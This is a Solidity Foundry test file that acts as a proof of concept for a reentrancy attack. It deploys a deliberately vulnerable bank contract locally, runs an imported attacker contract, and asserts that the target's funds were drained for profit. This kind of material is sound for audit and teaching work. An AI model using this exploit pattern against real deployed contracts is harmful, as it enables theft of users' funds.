// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {VulnerableBank, ReentrancyAttacker} from "../src/VulnerableBank.sol";

/**
 * PoA - Reentrancy Attack Validation
 * Target: 0xDEADBEEF00000000000000000000000000000001
 * Vulnerability: Standard Reentrancy
 */
contract ReentrancyPoA is Test {
    VulnerableBank public target;
    ReentrancyAttacker public attacker;
    
    address constant ATTACKER_ADDR = address(0xDEAD);
    uint256 constant INITIAL_BALANCE = 10 ether;
    
    function setUp() public {
        // Step 1: Deploy target contract
        target = new VulnerableBank();
        console.log("Target deployed:", address(target));
        
        // Step 2: Fund target contract
        vm.deal(address(target), 100 ether);
        
        // Step 3: Deploy attacker contract
        attacker = new ReentrancyAttacker(address(target));
        console.log("Attacker deployed:", address(attacker));
        
        // Step 4: Fund attacker
        vm.deal(ATTACKER_ADDR, INITIAL_BALANCE);
        
        console.log("=== Setup Complete ===");
        console.log("Target balance:", address(target).balance);
        console.log("Attacker balance:", ATTACKER_ADDR.balance);
    }
    
    function testExploit() public {
        vm.startPrank(ATTACKER_ADDR);
        
        uint256 balanceBefore = ATTACKER_ADDR.balance;
        uint256 targetBalanceBefore = address(target).balance;
        
        console.log("");
        console.log("=== Before Attack ===");
        console.log("Attacker balance:", balanceBefore);
        console.log("Target balance:", targetBalanceBefore);
        
        // Step 5: Execute reentrancy attack
        attacker.attack{value: 1 ether}();
        
        // Step 6: Withdraw profit
        attacker.withdraw();
        
        uint256 balanceAfter = ATTACKER_ADDR.balance;
        uint256 targetBalanceAfter = address(target).balance;
        
        console.log("");
        console.log("=== After Attack ===");
        console.log("Attacker balance:", balanceAfter);
        console.log("Target balance:", targetBalanceAfter);
        
        uint256 profit = balanceAfter - balanceBefore;
        console.log("");
        console.log("=== Profit ===");
        console.log("Profit:", profit);
        
        // Step 7: Verify attack success
        assertGt(profit, 0, "Attack failed: no profit");
        assertLt(targetBalanceAfter, targetBalanceBefore, "Target balance not drained");
        
        console.log("");
        console.log("Attack successful!");
        
        vm.stopPrank();
    }
}
